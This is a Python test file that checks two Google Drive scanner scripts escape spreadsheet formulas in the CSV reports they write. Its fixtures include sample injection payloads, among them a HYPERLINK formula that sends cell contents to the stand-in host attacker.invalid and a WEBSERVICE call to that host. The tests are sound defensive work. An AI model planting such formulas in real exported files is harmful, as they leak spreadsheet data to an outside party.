"""CSV cells built from Drive metadata must not be read as spreadsheet formulas.

Both scanners write Folder Path, Owner Email and MimeType from values that a
contributor on the shared drive controls. A top-level folder or a root-level
file whose name starts with a formula character is the entire Folder Path
cell, and Excel, LibreOffice and Google Sheets evaluate such a cell when the
report is opened.

These tests run each script end to end against a stubbed Drive client and
read the CSV it writes. A risky cell must come out with a single leading
quote, and a value that already starts with a quote gets one more, so two
different Drive values never produce the same cell.
"""

import csv
import os
import runpy
import sys
import tempfile
import types
import unittest
import unittest.mock
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
FOLDER = 'application/vnd.google-apps.folder'
DRIVE_ID = 'drive-1'
EXFIL = '=HYPERLINK("attacker.invalid?d="&A3&B3,"open")'
FORMULA_STARTS = ('=', '+', '-', '@', '\t', '\r')


class FakeRequest:
    def __init__(self, response):
        self._response = response

    def execute(self):
        return self._response


class FakeDriveService:
    def __init__(self, files):
        self._files = files

    def drives(self):
        class Drives:
            def list(self, **kwargs):
                return FakeRequest({'drives': [{'id': DRIVE_ID, 'name': 'Team Drive'}]})

        return Drives()

    def files(self):
        service = self

        class Files:
            def list(self, **kwargs):
                return FakeRequest({'files': [dict(f) for f in service._files]})

        return Files()


def folder(file_id, name, parent, owner='owner@example.com'):
    return {
        'id': file_id,
        'name': name,
        'mimeType': FOLDER,
        'parents': [parent],
        'modifiedTime': '2026-01-01T00:00:00Z',
        'owners': [{'emailAddress': owner}],
    }


def root_file(file_id, name, mime='text/plain', owner='owner@example.com'):
    return {
        'id': file_id,
        'name': name,
        'mimeType': mime,
        'parents': [DRIVE_ID],
        'size': '10',
        'modifiedTime': '2026-01-01T00:00:00Z',
        'owners': [{'emailAddress': owner}],
    }


FILES = [
    folder('evil', EXFIL, DRIVE_ID),
    folder('evil-child', 'Reports', 'evil'),
    folder('plus', '+SUM(1,1)', DRIVE_ID),
    folder('minus', '-1+1', DRIVE_ID),
    folder('at', '@SUM(1,1)', DRIVE_ID),
    folder('spaced', ' =1+1', DRIVE_ID),
    folder('benign', 'Finance', DRIVE_ID, owner='=1+1@example.com'),
    folder('quoted', "'=1+1", DRIVE_ID),
    folder('bare', '=1+1', DRIVE_ID),
    root_file('tab', '\t=1+1'),
    root_file('cr', '\r=1+1'),
    root_file('root-eq', '=WEBSERVICE("attacker.invalid")'),
    root_file('mime', 'notes.txt', mime='=1+1'),
]


def stub_modules(files):
    google = types.ModuleType('google')
    oauth2 = types.ModuleType('google.oauth2')
    service_account = types.ModuleType('google.oauth2.service_account')
    service_account.Credentials = unittest.mock.Mock()
    oauth2.service_account = service_account
    google.oauth2 = oauth2

    googleapiclient = types.ModuleType('googleapiclient')
    discovery = types.ModuleType('googleapiclient.discovery')
    discovery.build = lambda *args, **kwargs: FakeDriveService(files)
    googleapiclient.discovery = discovery

    dotenv = types.ModuleType('dotenv')
    dotenv.load_dotenv = lambda *args, **kwargs: None

    tqdm_module = types.ModuleType('tqdm')
    tqdm_module.tqdm = lambda iterable, **kwargs: iterable

    return {
        'google': google,
        'google.oauth2': oauth2,
        'google.oauth2.service_account': service_account,
        'googleapiclient': googleapiclient,
        'googleapiclient.discovery': discovery,
        'dotenv': dotenv,
        'tqdm': tqdm_module,
    }


class CsvFormulaInjectionMixin:
    def run_script(self, tmp):
        """Run the script and return the path of the CSV it wrote."""
        raise NotImplementedError

    def read_rows(self, files=FILES):
        with tempfile.TemporaryDirectory() as tmp:
            credentials = Path(tmp, 'placeholder-service-account')
            credentials.write_text('placeholder')
            cwd = os.getcwd()
            os.chdir(tmp)
            try:
                with unittest.mock.patch.dict(sys.modules, stub_modules(files)), \
                        unittest.mock.patch.dict(os.environ, {
                            'SERVICE_ACCOUNT_FILE': str(credentials),
                            'OUTPUT_CSV': str(Path(tmp, 'report.csv')),
                            'OUTPUT_TREE': str(Path(tmp, 'tree.txt')),
                        }):
                    csv_path = self.run_script(Path(tmp))
                with open(csv_path, newline='', encoding='utf-8') as f:
                    return list(csv.DictReader(f))
            finally:
                os.chdir(cwd)

    def by_id(self):
        return {row['Folder ID']: row for row in self.read_rows()}

    def test_top_level_folder_name_is_not_a_formula(self):
        self.assertEqual(self.by_id()['evil']['Folder Path'], "'" + EXFIL)

    def test_nested_path_under_formula_folder_is_not_a_formula(self):
        self.assertEqual(self.by_id()['evil-child']['Folder Path'], "'" + EXFIL + '/Reports')

    def test_every_formula_prefix_is_neutralized(self):
        rows = self.by_id()
        expected = {
            'plus': "'+SUM(1,1)",
            'minus': "'-1+1",
            'at': "'@SUM(1,1)",
            'tab': "'\t=1+1",
            'cr': "'\r=1+1",
            'root-eq': '\'=WEBSERVICE("attacker.invalid")',
        }
        for file_id, cell in expected.items():
            with self.subTest(file_id=file_id):
                self.assertEqual(rows[file_id]['Folder Path'], cell)

    def test_leading_whitespace_before_formula_is_neutralized(self):
        self.assertEqual(self.by_id()['spaced']['Folder Path'], "' =1+1")

    def test_owner_email_is_not_a_formula(self):
        self.assertEqual(self.by_id()['benign']['Owner Email'], "'=1+1@example.com")

    def test_mime_type_is_not_a_formula(self):
        self.assertEqual(self.by_id()['mime']['MimeType'], "'=1+1")

    def test_no_drive_sourced_cell_starts_a_formula(self):
        for row in self.read_rows():
            for column, cell in row.items():
                with self.subTest(column=column, cell=cell):
                    self.assertFalse(cell.startswith(FORMULA_STARTS), cell)
                    self.assertFalse(cell.lstrip().startswith(FORMULA_STARTS[:4]), cell)

    def test_benign_values_are_unchanged(self):
        row = self.by_id()['benign']
        self.assertEqual(row['Folder Path'], 'Finance')
        self.assertEqual(row['MimeType'], 'folder')
        self.assertEqual(row['Parent ID'], DRIVE_ID)

    def test_leading_quote_names_stay_distinct(self):
        rows = self.by_id()
        self.assertEqual(rows['bare']['Folder Path'], "'=1+1")
        self.assertEqual(rows['quoted']['Folder Path'], "''=1+1")


class OrgWideScriptTest(CsvFormulaInjectionMixin, unittest.TestCase):
    def run_script(self, tmp):
        runpy.run_path(str(REPO_ROOT / 'shared_drive_orgwide_analysis.py'), run_name='__main__')
        reports = list(Path(tmp, 'reports').glob('*_report_Team_Drive.csv'))
        self.assertEqual(len(reports), 1)
        return reports[0]


class SingleDriveScriptTest(CsvFormulaInjectionMixin, unittest.TestCase):
    def run_script(self, tmp):
        with unittest.mock.patch.object(sys, 'argv', ['shared_drive_analysis.py', '--drive-id', DRIVE_ID]):
            runpy.run_path(str(REPO_ROOT / 'shared_drive_analysis.py'), run_name='__main__')
        return Path(tmp, 'report.csv')


if __name__ == '__main__':
    unittest.main()
